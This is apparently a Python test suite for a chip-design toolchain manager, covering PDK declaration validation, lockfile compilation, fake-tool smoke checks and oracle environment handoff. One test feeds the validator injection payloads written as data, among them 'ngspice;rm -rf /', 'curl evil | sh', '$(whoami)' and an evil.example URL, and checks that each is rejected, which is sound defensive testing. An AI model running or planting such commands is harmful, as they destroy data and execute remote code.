"""Tests for PDK-agnostic toolchain declaration, recipe lock compilation, verification, and Oracle handoff (G-01..G-08, H-01..H-12, PHY-001..PHY-003)."""
from contextlib import redirect_stdout
from io import StringIO
import json
import os
from pathlib import Path
import subprocess
from tempfile import TemporaryDirectory
import unittest

from prism_core.toolchain import (
    TOOLCHAIN_LOCK_SCHEMA,
    TOOLCHAIN_SCHEMA,
    compile_toolchain_lock,
    validate_toolchain_declaration,
    version_satisfies,
)
from prism_runtime.cli import main
from prism_runtime.oracle_runner import run_l1_oracle
from prism_runtime.pre_hg1_runner import run_ralplan_evidence_pass
from prism_runtime.toolchain_runner import (
    check_toolchain,
    default_recipes_dir,
    load_recipes,
    plan_toolchain,
    verify_measurement_toolchain_provenance,
)

ENGINE = Path(__file__).resolve().parents[3]
BUNDLED_RECIPES = Path(__file__).resolve().parents[1] / 'prism_runtime/toolchain_recipes'
SKY130_PINNED_REV = '0fe599b2afb6708d281543108caf8310912f54af'


def _make_fake_tool(
    tools_base: Path,
    tid: str,
    version: str,
    binary: str,
    banner: str,
    *,
    smoke_body: str = '',
    rel_path: str | None = None,
) -> Path:
    exe = (tools_base / tid / version / rel_path) if rel_path else (tools_base / tid / version / 'bin' / binary)
    exe.parent.mkdir(parents=True, exist_ok=True)
    if smoke_body:
        body = smoke_body
    elif tid == 'ngspice':
        body = (
            '#!/usr/bin/env bash\n'
            'if [[ "$*" == *"--version"* ]]; then\n'
            f'  echo "{banner}"\n'
            '  exit 0\n'
            'fi\n'
            'echo "id_abs = 1.250000e-04"\n'
            'exit 0\n'
        )
    else:
        body = f'#!/usr/bin/env bash\necho "{banner}"\nexit 0\n'
    exe.write_text(body, encoding='utf-8')
    os.chmod(exe, 0o755)
    return exe


def _make_fake_pdk(
    pdk_base: Path,
    pdk_id: str,
    revision: str,
    *,
    required_subdirs: tuple[str, ...] = (),
    required_files: tuple[str, ...] = (),
) -> Path:
    pdir = pdk_base / pdk_id / revision
    pdir.mkdir(parents=True, exist_ok=True)
    (pdir / '.prism-pdk-revision').write_text(revision + '\n', encoding='utf-8')
    for sub in required_subdirs:
        (pdir / sub).mkdir(parents=True, exist_ok=True)
    for rel in required_files:
        fp = pdir / rel
        fp.parent.mkdir(parents=True, exist_ok=True)
        fp.write_text(f'* stub pdk file: {rel}\n', encoding='utf-8')
    return pdir


def _init_git(root: Path) -> str:
    subprocess.run(['git', '-C', str(root), 'init', '-q', '-b', 'main'], check=True)
    subprocess.run(['git', '-C', str(root), 'config', 'user.name', 'Test'], check=True)
    subprocess.run(['git', '-C', str(root), 'config', 'user.email', 'test@example.invalid'], check=True)
    subprocess.run(['git', '-C', str(root), 'add', '.'], check=True)
    subprocess.run(['git', '-C', str(root), 'commit', '-qm', 'init'], check=True)
    return subprocess.run(['git', '-C', str(root), 'rev-parse', 'HEAD'], check=True, capture_output=True, text=True).stdout.strip()


class ToolchainTests(unittest.TestCase):
    def test_g01_g04_declaration_validation_at_rev_matching_and_injection_rejection(self):
        rev = 'e' * 40
        good = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'ihp-sg13cmos5l', 'recipe': 'ihp-open-pdk', 'revision': rev},
            'tools': [
                {'id': 'ngspice', 'version': '==42'},
                {'id': 'magic', 'version': '>=8.3.657'},
                {'id': 'klayout', 'version': '>=0.29.11', 'python_module': True},
            ],
            'optional': [{'id': 'opensta', 'version': '*', 'needed_by': ['W_dig_lay']}],
            'containers': [{'id': 'librelane', 'recipe': 'librelane', 'digest': 'sha256:' + 'a' * 64, 'needed_by': ['W_dig_lay']}],
        }
        norm = validate_toolchain_declaration(
            good,
            contract={'pdk': 'ihp-sg13cmos5l'},
            intent_spec={'process_pdk': 'ihp-sg13cmos5l'},
        )
        self.assertEqual(len(norm['declaration_sha256']), 64)
        self.assertTrue(version_satisfies('8.3.684', '>=8.3.657'))
        self.assertFalse(version_satisfies('0.28.16', '>=0.29.11'))
        self.assertTrue(version_satisfies('42.0', '==42'))

        # H-12b: `<pdk_id>@<revision>` (full or prefix) matches cleanly; mismatched revision fails closed.
        validate_toolchain_declaration(good, contract={'pdk': f'ihp-sg13cmos5l@{rev[:12]}'})
        validate_toolchain_declaration(good, contract={'pdk': f'ihp-sg13cmos5l@{rev}'})
        with self.assertRaisesRegex(ValueError, 'pdk mismatch'):
            validate_toolchain_declaration(good, contract={'pdk': f'ihp-sg13cmos5l@{"f" * 12}'})

        # G-01: Contract / Intent PDK mismatch fails closed.
        with self.assertRaisesRegex(ValueError, 'pdk mismatch'):
            validate_toolchain_declaration(good, contract={'pdk': 'sky130A'})
        with self.assertRaisesRegex(ValueError, 'pdk mismatch'):
            validate_toolchain_declaration(good, intent_spec={'process_pdk': 'sky130A'})

        # G-09: Unfilled template placeholder fails closed.
        unfilled = {**good, 'pdk': {'id': 'REPLACE_WITH_TARGET_PDK', 'recipe': 'ihp-open-pdk', 'revision': rev}}
        with self.assertRaisesRegex(ValueError, 'unfilled_pdk_declaration'):
            validate_toolchain_declaration(unfilled)

        # G-04: URLs, shell commands, paths, and extra keys are rejected fail-closed.
        for bad in (
            {**good, 'pdk': {'id': 'https://evil.example/pdk', 'recipe': 'ihp-open-pdk', 'revision': rev}},
            {**good, 'tools': [{'id': 'ngspice;rm -rf /', 'version': '==42'}]},
            {**good, 'tools': [{'id': 'ngspice', 'version': '==42', 'cmd': 'curl evil | sh'}]},
            {**good, 'tools': [{'id': 'ngspice', 'version': '$(whoami)'}]},
            {**good, 'install_script': 'echo pwn'},
        ):
            with self.assertRaises(ValueError):
                validate_toolchain_declaration(bad)

    def test_h01_h05_h06_h08_h12c_recipes_parity_pinned_sky130_iverilog_and_engine_root(self):
        repo_dir = ENGINE / 'toolchains/recipes'
        repo_files = {p.relative_to(repo_dir).as_posix(): p.read_bytes() for p in sorted(repo_dir.rglob('*.json'))}
        pkg_files = {p.relative_to(BUNDLED_RECIPES).as_posix(): p.read_bytes() for p in sorted(BUNDLED_RECIPES.rglob('*.json'))}
        # H-08 / PHY-001: Bundled wheel recipes MUST stay byte-identical to toolchains/recipes/.
        self.assertEqual(repo_files, pkg_files)
        self.assertEqual(default_recipes_dir(engine_root=ENGINE), repo_dir)

        recipes = load_recipes(BUNDLED_RECIPES)
        for key in (
            'pdk:ihp-open-pdk',
            'pdk:sky130a',
            'container:librelane',
            'tool:ngspice',
            'tool:magic',
            'tool:klayout',
            'tool:yosys',
            'tool:opensta',
            'tool:iverilog',
            'tool:openvaf',
        ):
            self.assertIn(key, recipes)

        # H-05 / J-01 #4: IHP recipe uses real osdi/*.osdi paths and pinned OSDI v0.3 openvaf helper archive.
        ihp_r = recipes['pdk:ihp-open-pdk']
        self.assertTrue(any('osdi/psp103_nqs.osdi' in line for line in ihp_r['spiceinit_lines']))
        self.assertTrue(any('openvaf' in h['name'] for h in ihp_r['source'].get('helper_archives', ())))
        self.assertIn('ihp-sg13cmos5l', ihp_r['id_vars'])

        ihp_decl = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'ihp-sg13cmos5l', 'recipe': 'ihp-open-pdk', 'revision': '1' * 40},
            'tools': [
                {'id': 'ngspice', 'version': '==42'},
                {'id': 'magic', 'version': '>=8.3.657'},
                {'id': 'iverilog', 'version': '>=12.0'},
            ],
            'containers': [{'id': 'librelane', 'recipe': 'librelane', 'digest': 'sha256:' + 'b' * 64}],
        }
        sky_decl = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': SKY130_PINNED_REV},
            'tools': [{'id': 'ngspice', 'version': '>=42'}, {'id': 'yosys', 'version': '>=0.33'}],
        }
        ihp_lock = compile_toolchain_lock(ihp_decl, recipes)
        sky_lock = compile_toolchain_lock(sky_decl, recipes)
        self.assertEqual(ihp_lock['schema'], TOOLCHAIN_LOCK_SCHEMA)
        self.assertEqual(ihp_lock['pdk']['target_dir'], f'/opt/prism-pdk/ihp-sg13cmos5l/{"1" * 40}')
        self.assertEqual(sky_lock['pdk']['target_dir'], f'/opt/prism-pdk/sky130A/{SKY130_PINNED_REV}')
        self.assertEqual(sky_lock['pdk']['source_type'], 'volare_tar_zst')
        self.assertGreaterEqual(len(sky_lock['pdk']['assets']), 4)
        self.assertEqual(ihp_lock['containers'][0]['readonly_flags'], ['--network=none', '--read-only'])

        # H-06: Unpinned SKY130A Volare revision fails closed.
        with self.assertRaisesRegex(ValueError, 'no pinned prebuilt archive hashes'):
            compile_toolchain_lock(
                {**sky_decl, 'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': '2' * 40}},
                recipes,
            )

        # Unknown recipe fails closed (G-04).
        with self.assertRaisesRegex(ValueError, 'unknown PDK recipe'):
            compile_toolchain_lock(
                {**ihp_decl, 'pdk': {'id': 'custom', 'recipe': 'untrusted-recipe', 'revision': '1' * 40}},
                recipes,
            )

    def test_h03_h04_h11_provisioning_scripts_syntax_and_security_invariants(self):
        rel_script = ENGINE / 'tools/worker/provision-release.sh'
        tc_script = ENGINE / 'tools/worker/provision-toolchain.sh'
        for script in (rel_script, tc_script):
            self.assertTrue(script.is_file())
            proc = subprocess.run(
                ['bash', '--noprofile', '--norc', '-n', str(script)],
                capture_output=True, text=True, env={'PATH': '/usr/bin:/bin'},
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)

        rel_txt = rel_script.read_text(encoding='utf-8')
        # H-04: src lives inside root-only 0700 private/ and worker write-denial is verified.
        self.assertIn('PRIVATE_DIR="${BASE}/private"', rel_txt)
        self.assertIn('chmod 0700 "$PRIVATE_DIR"', rel_txt)
        self.assertIn('SRC="${PRIVATE_DIR}/src"', rel_txt)
        self.assertIn('could bypass isolation and write to', rel_txt)
        # H-11: unmount existing RO bind before chmod/sync on re-run.
        self.assertLess(rel_txt.index('umount "$REL"'), rel_txt.index('chmod 0755 "$BASE"'))

        tc_txt = tc_script.read_text(encoding='utf-8')
        # H-03: final --prefix + DESTDIR staging, KLayout LD_LIBRARY_PATH wrapper, build-dep preflight, post-install smoke.
        self.assertIn('--prefix="$TOOL_TARGET"', tc_txt)
        self.assertIn('DESTDIR="$STAGE_DESTDIR"', tc_txt)
        self.assertIn('LD_LIBRARY_PATH', tc_txt)
        self.assertIn('volare_tar_zst', tc_txt)
        self.assertIn('ihp-osdi-compile', tc_txt)
        self.assertIn('dpkg-query', tc_txt)

    def test_h02_phy002_phy003_empty_pdk_broken_tool_launcher_fallback_and_klayout_pymod(self):
        with TemporaryDirectory() as td:
            base = Path(td)
            tools_base = base / 'tools'
            pdk_base = base / 'pdk'
            chip = base / 'sky-chip'
            (chip / 'governance').mkdir(parents=True)
            (chip / 'verify').mkdir(parents=True)

            # H-02 negative: EMPTY PDK directory (subdirs only, no real files) MUST FAIL!
            _make_fake_pdk(
                pdk_base, 'sky130A', SKY130_PINNED_REV,
                required_subdirs=('libs.tech/ngspice', 'libs.tech/magic', 'libs.tech/klayout', 'libs.ref/sky130_fd_sc_hd/lib'),
            )
            # Broken ngspice (outputs no id_abs) MUST FAIL functional smoke!
            _make_fake_tool(
                tools_base, 'ngspice', '42', 'ngspice', 'ngspice-42',
                smoke_body='#!/usr/bin/env bash\nif [[ "$*" == *"--version"* ]]; then echo "ngspice-42"; exit 0; fi\necho "fatal: missing osdi"\nexit 1\n',
            )
            # PHY-002: Broken internal magic binary (exit 127) alongside working bin/magic launcher!
            _make_fake_tool(
                tools_base, 'magic', '8.3.684', 'magic', '8.3.684',
                rel_path='lib/magic/sys/magicexec',
                smoke_body='#!/usr/bin/env bash\necho "missing libtcl" >&2\nexit 127\n',
            )
            _make_fake_tool(
                tools_base, 'magic', '8.3.684', 'magic', '8.3.684',
                rel_path='bin/magic',
                smoke_body='#!/usr/bin/env bash\necho "8.3.684"\nexit 0\n',
            )
            # PHY-003: KLayout with pymod under lib/klayout/pymod + shared lib dir!
            _make_fake_tool(tools_base, 'klayout', '0.30.5', 'klayout', 'KLayout 0.30.5')
            pymod_pkg = tools_base / 'klayout/0.30.5/lib/klayout/pymod/klayout'
            pymod_pkg.mkdir(parents=True, exist_ok=True)
            (pymod_pkg / '__init__.py').write_text('', encoding='utf-8')
            (pymod_pkg / 'db.py').write_text('class Layout:\n    pass\n', encoding='utf-8')

            (chip / 'governance/contract.json').write_text(
                json.dumps({'pdk': f'sky130A@{SKY130_PINNED_REV[:12]}', 'chip_name': 'sky-demo'}),
                encoding='utf-8',
            )
            (chip / 'governance/toolchain.json').write_text(json.dumps({
                'schema': TOOLCHAIN_SCHEMA,
                'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': SKY130_PINNED_REV},
                'tools': [
                    {'id': 'ngspice', 'version': '==42'},
                    {'id': 'magic', 'version': '>=8.3.657'},
                    {'id': 'klayout', 'version': '>=0.29.11', 'python_module': True},
                ],
            }), encoding='utf-8')

            bad_chk = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            self.assertFalse(bad_chk['ok'])
            self.assertFalse(bad_chk['pdk_ok'])
            self.assertIn('実体ファイル欠落', bad_chk['pdk']['detail'])

            # Populate non-empty PDK files so tool-level smoke checks run cleanly.
            _make_fake_pdk(
                pdk_base, 'sky130A', SKY130_PINNED_REV,
                required_files=(
                    'sky130A/libs.tech/ngspice/sky130.lib.spice',
                    'sky130A/libs.tech/magic/sky130A.tech',
                    'sky130A/libs.tech/klayout/tech/sky130A.lyt',
                    'sky130A/libs.ref/sky130_fd_sc_hd/lib/sky130_fd_sc_hd__tt_025C_1v80.lib',
                ),
            )
            tool_chk = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            self.assertTrue(tool_chk['pdk_ok'], tool_chk['pdk'])
            by_id = {t['id']: t for t in tool_chk['tools']}
            self.assertFalse(by_id['ngspice']['ok'])  # H-02: broken functional smoke rejected!
            self.assertTrue(by_id['magic']['ok'], by_id['magic'])  # PHY-002: working launcher chosen over exit 127!
            self.assertTrue(by_id['klayout']['ok'], by_id['klayout'])  # PHY-003: lib/klayout/pymod discovered!

            # Now remove klayout pymod -> diagnostic detail must explain searched paths (PHY-003).
            (pymod_pkg / 'db.py').unlink()
            (pymod_pkg / '__init__.py').unlink()
            no_pymod = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            kl_row = next(t for t in no_pymod['tools'] if t['id'] == 'klayout')
            self.assertFalse(kl_row['ok'])
            self.assertIn('pymod', kl_row['detail'])

    def test_g05_g06_g07_check_diagnostics_oracle_handoff_and_ralplan_precheck(self):
        with TemporaryDirectory() as td:
            base = Path(td)
            tools_base = base / 'tools'
            pdk_base = base / 'pdk'
            chip = base / 'sky-chip'
            (chip / 'governance').mkdir(parents=True)
            (chip / 'verify').mkdir(parents=True)

            rev_sky = SKY130_PINNED_REV
            rev_ihp = '4' * 40
            _make_fake_pdk(
                pdk_base, 'sky130A', rev_sky,
                required_subdirs=('libs.tech/ngspice', 'libs.tech/magic', 'libs.tech/klayout', 'libs.ref/sky130_fd_sc_hd/lib'),
                required_files=(
                    'sky130A/libs.tech/ngspice/sky130.lib.spice',
                    'sky130A/libs.tech/magic/sky130A.tech',
                    'sky130A/libs.tech/klayout/tech/sky130A.lyt',
                    'sky130A/libs.ref/sky130_fd_sc_hd/lib/sky130_fd_sc_hd__tt_025C_1v80.lib',
                ),
            )
            _make_fake_pdk(
                pdk_base, 'ihp-sg13cmos5l', rev_ihp,
                required_subdirs=('libs.tech/ngspice/models',),
                required_files=('libs.tech/ngspice/models/cornerMOSlv.lib',),
            )
            _make_fake_tool(tools_base, 'ngspice', '42', 'ngspice', 'ngspice-42')
            _make_fake_tool(tools_base, 'magic', '8.3.684', 'magic', '8.3.684')
            # Deliberately install an old klayout (0.28.16) to test G-05 diagnostic failure!
            _make_fake_tool(tools_base, 'klayout', '0.28.16', 'klayout', 'KLayout 0.28.16')

            (chip / 'governance/contract.json').write_text(json.dumps({'pdk': 'sky130A', 'chip_name': 'sky-demo'}), encoding='utf-8')
            (chip / 'governance/toolchain.json').write_text(json.dumps({
                'schema': TOOLCHAIN_SCHEMA,
                'pdk': {'id': 'sky130A', 'recipe': 'sky130a', 'revision': rev_sky},
                'tools': [
                    {'id': 'ngspice', 'version': '==42'},
                    {'id': 'klayout', 'version': '>=0.29.11'},
                ],
            }), encoding='utf-8')

            # G-03 plan writes external lockfile cleanly.
            lock_out = base / 'out' / 'toolchain.lock.json'
            plan_res = plan_toolchain(chip, lock_out=lock_out, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            self.assertTrue(lock_out.is_file())
            self.assertFalse(plan_res['already_satisfied'])

            # G-05 check detects old klayout and formats required vs detected + next command.
            chk_fail = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
            self.assertFalse(chk_fail['ok'])
            self.assertTrue(chk_fail['pdk_ok'])
            self.assertFalse(chk_fail['eda_ok'])
            self.assertIn('必要 >=0.29.11 ／ いま 0.28.16', chk_fail['formatted_text'])
            self.assertIn('次の操作： prism toolchain plan --root', chk_fail['formatted_text'])

            # G-07: ralplan-evidence halts BEFORE Feasibility Study when toolchain fails!
            (chip / 'verify/run_feasibility.py').write_text('raise SystemExit(99)\n', encoding='utf-8')
            (chip / 'verify/run_l1.py').write_text('import json, os\nprint(json.dumps({"schema":"prism.l1-measurement/v1","blockers":[],"metrics":{"pdk_ok":1}}))\n', encoding='utf-8')
            commit1 = _init_git(chip)
            from unittest.mock import patch
            iso_home = base / 'iso_home'
            iso_home.mkdir()
            with patch.dict(os.environ, {
                'PRISM_TOOLS_BASE': str(tools_base),
                'PRISM_PDK_BASE': str(pdk_base),
                'HOME': str(iso_home),
                'PATH': '/usr/bin:/bin',
            }):
                ev_blocked = run_ralplan_evidence_pass(chip, commit1)
                self.assertEqual(ev_blocked['status'], 'MECHANICAL_BLOCKED')
                self.assertEqual(ev_blocked['blocked_reasons'][0]['code'], 'TOOLCHAIN_MISSING_OR_MISMATCH')

                # Now upgrade klayout to 0.30.5 -> check passes & oracle receives PRISM_PDK_ROOT + .spiceinit + provenance!
                _make_fake_tool(tools_base, 'klayout', '0.30.5', 'klayout', 'KLayout 0.30.5')
                chk_ok = check_toolchain(chip, tools_base=tools_base, pdk_base=pdk_base, search_path='')
                self.assertTrue(chk_ok['ok'], chk_ok)

                (chip / 'verify/run_l1.py').write_text(
                    'import json, os\n'
                    'from pathlib import Path\n'
                    'home_si = Path(os.environ["HOME"]) / ".spiceinit"\n'
                    'assert home_si.is_file() and "ngbehavior=hsa" in home_si.read_text()\n'
                    'assert os.environ["PRISM_PDK_ID"] == "sky130A"\n'
                    'assert os.environ["PRISM_PDK_REVISION"] == "' + rev_sky + '"\n'
                    'assert Path(os.environ["PRISM_PDK_ROOT"]).is_dir()\n'
                    'print(json.dumps({"schema":"prism.l1-measurement/v1","recipe":"sky-demo/v1","corners":["tt_27c"],'
                    '"metrics":{"pdk_env_ok":1},"blockers":[],"raw_sha256":"' + 'a' * 64 + '","visuals":[]}))\n',
                    encoding='utf-8',
                )
                subprocess.run(['git', '-C', str(chip), 'add', 'verify/run_l1.py'], check=True)
                subprocess.run(['git', '-C', str(chip), 'commit', '-qm', 'l1 probe'], check=True)
                commit2 = subprocess.run(['git', '-C', str(chip), 'rev-parse', 'HEAD'], check=True, capture_output=True, text=True).stdout.strip()

                l1_out = run_l1_oracle(chip, commit2)
                self.assertEqual(l1_out['measurement']['blockers'], [])
                self.assertEqual(l1_out['toolchain_provenance']['pdk_id'], 'sky130A')
                self.assertEqual(l1_out['toolchain_provenance']['pdk_revision'], rev_sky)
                self.assertEqual(l1_out['toolchain_provenance']['tools']['klayout']['version'], '0.30.5')

                # G-06: Reject mismatched tool version reported by measurement provenance.
                with self.assertRaisesRegex(ValueError, 'tool version mismatch'):
                    verify_measurement_toolchain_provenance(
                        {'toolchain_provenance': {'pdk_id': 'sky130A', 'pdk_revision': rev_sky, 'tools': {'klayout': {'version': '0.28.16'}}}},
                        l1_out['toolchain_provenance'],
                    )

                # CLI `prism toolchain check --root ... --json` exits 0 when satisfied.
                buf = StringIO()
                with redirect_stdout(buf):
                    rc = main(['toolchain', 'check', '--root', str(chip), '--json'])
                self.assertEqual(rc, 0)
                cli_doc = json.loads(buf.getvalue())
                self.assertTrue(cli_doc['ok'])
                self.assertEqual(cli_doc['provenance']['pdk_id'], 'sky130A')

    def test_gf180mcu_netgen_ciel_layout_pdk_root_normalization_librelane_and_intent_matching(self):
        from unittest.mock import patch
        from prism_runtime.toolchain_runner import resolve_oracle_toolchain_env

        gf_rev = '1689ac3f2dc763876eaf967227c7dfe831b031ae'
        recipes = load_recipes(BUNDLED_RECIPES)
        self.assertIn('pdk:gf180mcu', recipes)
        self.assertIn('tool:netgen', recipes)
        self.assertIn('tool:iverilog', recipes)

        gf_decl = {
            'schema': TOOLCHAIN_SCHEMA,
            'pdk': {'id': 'gf180mcuD', 'recipe': 'gf180mcu', 'revision': gf_rev},
            'tools': [
                {'id': 'ngspice', 'version': '>=42'},
                {'id': 'magic', 'version': '>=8.3.657'},
                {'id': 'netgen', 'version': '>=1.5.200'},
                {'id': 'iverilog', 'version': '>=12.0'},
                {'id': 'klayout', 'version': '>=0.29.11', 'python_module': True},
            ],
            'containers': [
                {'id': 'librelane', 'recipe': 'librelane', 'digest': 'sha256:' + 'd' * 64, 'needed_by': ['W_digital']},
            ],
        }

        # #8: Free-text intent_spec.process_pdk containing pdk.id matches; conflicting PDK fails clearly.
        validate_toolchain_declaration(
            gf_decl,
            contract={'pdk': f'gf180mcuD@{gf_rev[:12]}'},
            intent_spec={'process_pdk': 'GF180MCU gf180mcuD / wafer.space Run 3'},
        )
        with self.assertRaisesRegex(ValueError, 'must match or include "gf180mcuD"'):
            validate_toolchain_declaration(gf_decl, intent_spec={'process_pdk': 'SkyWater sky130A shuttle'})

        # #1, #5, #6: Lock compilation resolves GF180MCU TT GF26g assets, netgen 1.5.337, and LibreLane offline/user flags.
        lock = compile_toolchain_lock(gf_decl, recipes)
        self.assertEqual(lock['pdk']['source_type'], 'volare_tar_zst')
        self.assertEqual(len(lock['pdk']['assets']), 4)
        self.assertTrue(any(t['id'] == 'netgen' and t['version'] == '1.5.337' for t in lock['tools']))
        ll = lock['containers'][0]
        self.assertIn('--manual-pdk', ll['offline_flags'])
        self.assertIn('gf180mcuD', ll['offline_flags'])
        self.assertIn('--user', ll['docker_user_flags'])
        self.assertTrue(any('CELL_LIBS' in n for n in ll['compat_notes']))

        # #2, #3, #4, #7: Ciel layout auto-discovery + PRISM_PDK_ROOT parent normalization + ~/.local prefix klayout pymod + magic prelude.
        with TemporaryDirectory() as td:
            base = Path(td)
            ciel_home = base / 'ciel_home'
            ver_dir = ciel_home / 'ciel' / 'gf180mcu' / 'versions' / gf_rev
            pdk_var = ver_dir / 'gf180mcuD'
            for rel in (
                'libs.tech/ngspice/design.ngspice',
                'libs.tech/ngspice/sm141064.ngspice',
                'libs.tech/magic/gf180mcuD.tech',
                'libs.tech/klayout/tech/gf180mcuD.lyt',
                'libs.tech/netgen/gf180mcuD_setup.tcl',
            ):
                fp = pdk_var / rel
                fp.parent.mkdir(parents=True, exist_ok=True)
                fp.write_text(f'* stub {rel}\n', encoding='utf-8')

            # Simulate user-local prefix (~/.local/bin + ~/.local/lib/klayout/pymod) without /opt/prism-tools!
            local_prefix = base / 'user_local'
            local_bin = local_prefix / 'bin'
            local_bin.mkdir(parents=True)
            for name, script in (
                ('ngspice', '#!/usr/bin/env bash\nif [[ "$*" == *"--version"* ]]; then echo "ngspice-42"; exit 0; fi\necho "id_abs = 2.1e-4"\nexit 0\n'),
                ('magic', '#!/usr/bin/env bash\necho "8.3.684"\nexit 0\n'),
                ('netgen', '#!/usr/bin/env bash\necho "Netgen 1.5.337"\nexit 0\n'),
                ('iverilog', '#!/usr/bin/env bash\necho "Icarus Verilog version 12.0"\nexit 0\n'),
                ('klayout', '#!/usr/bin/env bash\necho "KLayout 0.30.5"\nexit 0\n'),
            ):
                exe = local_bin / name
                exe.write_text(script, encoding='utf-8')
                os.chmod(exe, 0o755)
            pymod = local_prefix / 'lib/klayout/pymod/klayout'
            pymod.mkdir(parents=True)
            (pymod / '__init__.py').write_text('', encoding='utf-8')
            (pymod / 'db.py').write_text('class Layout:\n    pass\n', encoding='utf-8')

            chip = base / 'gf-chip'
            (chip / 'governance').mkdir(parents=True)
            (chip / 'governance/contract.json').write_text(json.dumps({'pdk': 'gf180mcuD'}), encoding='utf-8')
            (chip / 'governance/toolchain.json').write_text(json.dumps(gf_decl), encoding='utf-8')

            # 1. Auto-discover via CIEL_HOME without PRISM_PDK_ROOT or symlinks!
            with patch.dict(os.environ, {'CIEL_HOME': str(ciel_home), 'PRISM_PDK_ROOT': ''}):
                chk = check_toolchain(
                    chip,
                    tools_base=base / 'empty_tools',
                    pdk_base=base / 'empty_pdk',
                    search_path=str(local_bin),
                )
            self.assertTrue(chk['ok'], chk['formatted_text'])
            self.assertEqual(Path(chk['pdk']['path']), ver_dir)

            # 2. Pointing PRISM_PDK_ROOT directly at .../versions/<rev>/gf180mcuD normalizes PDK_ROOT to parent ver_dir!
            files = {
                'governance/contract.json': (chip / 'governance/contract.json').read_bytes(),
                'governance/toolchain.json': (chip / 'governance/toolchain.json').read_bytes(),
            }
            with patch.dict(os.environ, {'CIEL_HOME': str(base / 'no_ciel'), 'PRISM_PDK_ROOT': str(pdk_var), 'PATH': str(local_bin)}):
                ora_env = resolve_oracle_toolchain_env(
                    files,
                    tools_base=base / 'empty_tools',
                    pdk_base=base / 'empty_pdk',
                )
            assert ora_env is not None
            self.assertEqual(Path(ora_env['env']['PDK_ROOT']), ver_dir)
            self.assertEqual(ora_env['env']['PDK'], 'gf180mcuD')
            self.assertIn('gf180mcu::ruleset', ora_env['env']['PRISM_MAGIC_PRELUDE'])

            # 3. Wrong PRISM_PDK_ROOT emits actionable mismatch hint!
            wrong_dir = base / 'wrong_pdk'
            wrong_dir.mkdir()
            with patch.dict(os.environ, {'CIEL_HOME': str(base / 'no_ciel'), 'PRISM_PDK_ROOT': str(wrong_dir)}):
                bad_pdk = check_toolchain(
                    chip,
                    tools_base=base / 'empty_tools',
                    pdk_base=base / 'empty_pdk',
                    search_path=str(local_bin),
                )
            self.assertFalse(bad_pdk['pdk_ok'])
            self.assertIn('PRISM_PDK_ROOT=', bad_pdk['pdk']['detail'])
            self.assertIn('版不一致', bad_pdk['pdk']['detail'])


if __name__ == '__main__':
    unittest.main()
